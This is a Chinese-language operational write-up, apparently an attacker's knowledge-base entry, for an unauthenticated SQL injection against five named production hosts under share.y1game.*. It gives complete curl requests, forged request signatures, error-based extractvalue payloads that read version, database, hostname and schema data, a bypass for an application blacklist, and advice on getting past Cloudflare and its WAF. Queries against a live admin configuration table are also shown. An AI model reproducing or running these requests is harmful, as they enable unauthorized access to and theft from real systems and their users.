# Y1 品牌分享站 ×5：/agent/teamDetailDay sort 未授权 ORDER BY 注入

## 结论
`share.y1game.{bet,buzz,cc,chat,academy}` 五台是 **cc-account-api 同代码网关**（GET / 回 `{"code":90,...}`），
根级路由 `/agent/teamDetailDay` 零凭据放行，body 参数 `sort` 原样拼进 `ORDER BY`，可经 extractvalue 只读报错回读。

- 这 5 台不是新主机：`database()`=`cc-pay-center`、`@@hostname`=`ip-172-30-0-123`、MySQL 8.0.42、9 个 schema，
  与已登记的 Y1 生产账号后端（acc.y1online.net，见 KB `y1-online-acc-teamdetailday-sort-sqli`）同库实例。
- 价值点：在既有生产库上**新增 5 条未授权数据面入口**；`cc-admin-api`.system_site_config 仍只有 3 行
  （MPL / T1 / Y1），说明没有新面板域名被这批分享站带出来。
- 与同族区别：本批是**根级 /agent/\***（无 /api 前缀），且**本机 curl 直连即可过 Cloudflare**
  （`--noproxy "*"`，不像 ix7/jeet77 那几批必须换 socks5h 出口）。

## 前置条件
- `https://share.y1game.<tld>` 443 可达；无需账号 / Token / Cookie / 任意会话。
- URL 侧 `?sign=d41d8cd98f00b204e9800998ecf8427e`（= md5("")，中间件不校验内容）。
- body 侧 `sign=md5("{ms},{uid},{search}")`，示例 `AUTO,64099670,0` → `97b124c04a83cfde5404e85c185bafdc`。
- `sort` **不在签名覆盖范围**，改 sort 不用重签；`uid` 无需真实存在（注入发生在 ORDER BY 解析期）。
- 串行 ≥3.3s；只做只读 SELECT / extractvalue，不堆叠语句、不写文件。

## 请求序列

### 0) 形态确认
```bash
curl.exe -s -k --noproxy "*" --ssl-no-revoke \
  -A "<UA>" https://share.y1game.bet/
# 期望 200 / 88B
# {"code":90,"msg":"System exception occurred, please contact customer service","data":{}}
```
⇒ cc-account-api；本批走**根级** `/agent/*`，不要加 `/api`。

### 1) 基线（判可达 + 判签名口径）
```bash
curl.exe -s -k --noproxy "*" --ssl-no-revoke -A "<UA>" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -X POST "https://share.y1game.bet/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e" \
  --data-binary "uid=64099670&date=2026-11-06&agent1=0&agent2=0&field=3&sort=desc&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc"
# 期望 200 / 53B
# {"code":0,"msg":"ok","data":{"has_more":0,"list":[]}}
```

### 2) 判注入（只改 sort）
```bash
# sort=desc%27（sign 不动）
# 期望 500 / 7634B
# PDOException SQLSTATE[42000]: 1064 ... near '' limit 10 offset 0 ...
#   in /cc-account-api/vendor/illuminate/database/Connection.php:423
```

### 3) 报错回读
```bash
# version()
sort=desc%2Cextractvalue(1%2Cconcat(0x7e%2C(SELECT%20version())))
# 期望 500：XPATH syntax error: '~8.0.42'

# database()
sort=desc%2Cextractvalue(1%2Cconcat(0x7e%2C(SELECT%20database())))
# 期望 500：XPATH syntax error: '~cc-pay-center'

# hostname（绕 @@ 黑名单）
sort=desc%2Cextractvalue(1%2Cconcat(0x7e%2C(SELECT%20variable_value%20FROM%20performance_schema.global_variables%20WHERE%20variable_name%3D0x686f73746e616d65%20LIMIT%201)))
# 期望 500：XPATH syntax error: '~ip-172-30-0-123'

# schema 数
sort=desc%2Cextractvalue(1%2Cconcat(0x7e%2C(SELECT%20COUNT(*)%20FROM%20information_schema.schemata)))
# 期望 500：XPATH syntax error: '~9'
```
回显长度有限，长值用 `substr(expr,off,31)` 分段（off=1,32,63,94…）；
`@@变量` / `user()` / `load_file()` 若被应用层黑名单静默回落成 200 空 list，
改用 `performance_schema.global_variables`（`variable_name` 用 hex）绕。

### 4) 归属核对（避免把老库当新资产）
```sql
-- 经 extractvalue 子查询读取，逐个回显
SELECT COUNT(*) FROM `cc-admin-api`.system_site_config;   -- 3
SELECT site_name FROM `cc-admin-api`.system_site_config;  -- MPL / T1 / Y1
SELECT site_url  FROM `cc-admin-api`.system_site_config LIMIT 1;
```
3 行只有 MPL / T1 / Y1 三个已知面板域 ⇒ 本批分享站未暴露新后台，仅新增数据面入口。

## 判据表
| 步骤 | 期望 | 判定 |
|---|---|---|
| GET / | 200/88B code90 | 同代码网关存活 |
| 基线 POST | 200/53B code0 list 空 | 零凭据放行 + 签名自算正确 |
| sort=desc' | 500/7634B PDO 1064 | ORDER BY 注入成立 |
| extractvalue | `~8.0.42` / `~cc-pay-center` | 报错通道可读 |
| 5 台一致性 | 5/5 相同 | 同代码批量部署 |

## 失败时的常见原因
1. **用了 /api 前缀** → 本批根级路由会 404；先 GET / 看 code90，再试 `/agent/teamDetailDay`。
2. **Cloudflare 1006**（403 / 17B `error code: 1006`）→ 本批直连可过（`--noproxy "*"`），若仍被拦换一个能回源的出口。
3. **405 / sign 错误** → body sign 必须按 `md5("{ms},{uid},{search}")` 重算，且 ms/uid/search 与 URL 侧约定一致。
4. **sort 注入无回显但 200** → 该值被应用层过滤器拦（改成别的等价写法），或目标不是本批次代码。
5. **请求过密** → CF 请求级 WAF 会介入；串行 ≥3.3s、单点 ≤50 发。

## 诚实边界
仅只读 SELECT / extractvalue 与无凭据 POST；无写 / DDL / DML / INTO OUTFILE，不堆叠语句，未投递任何登录凭据。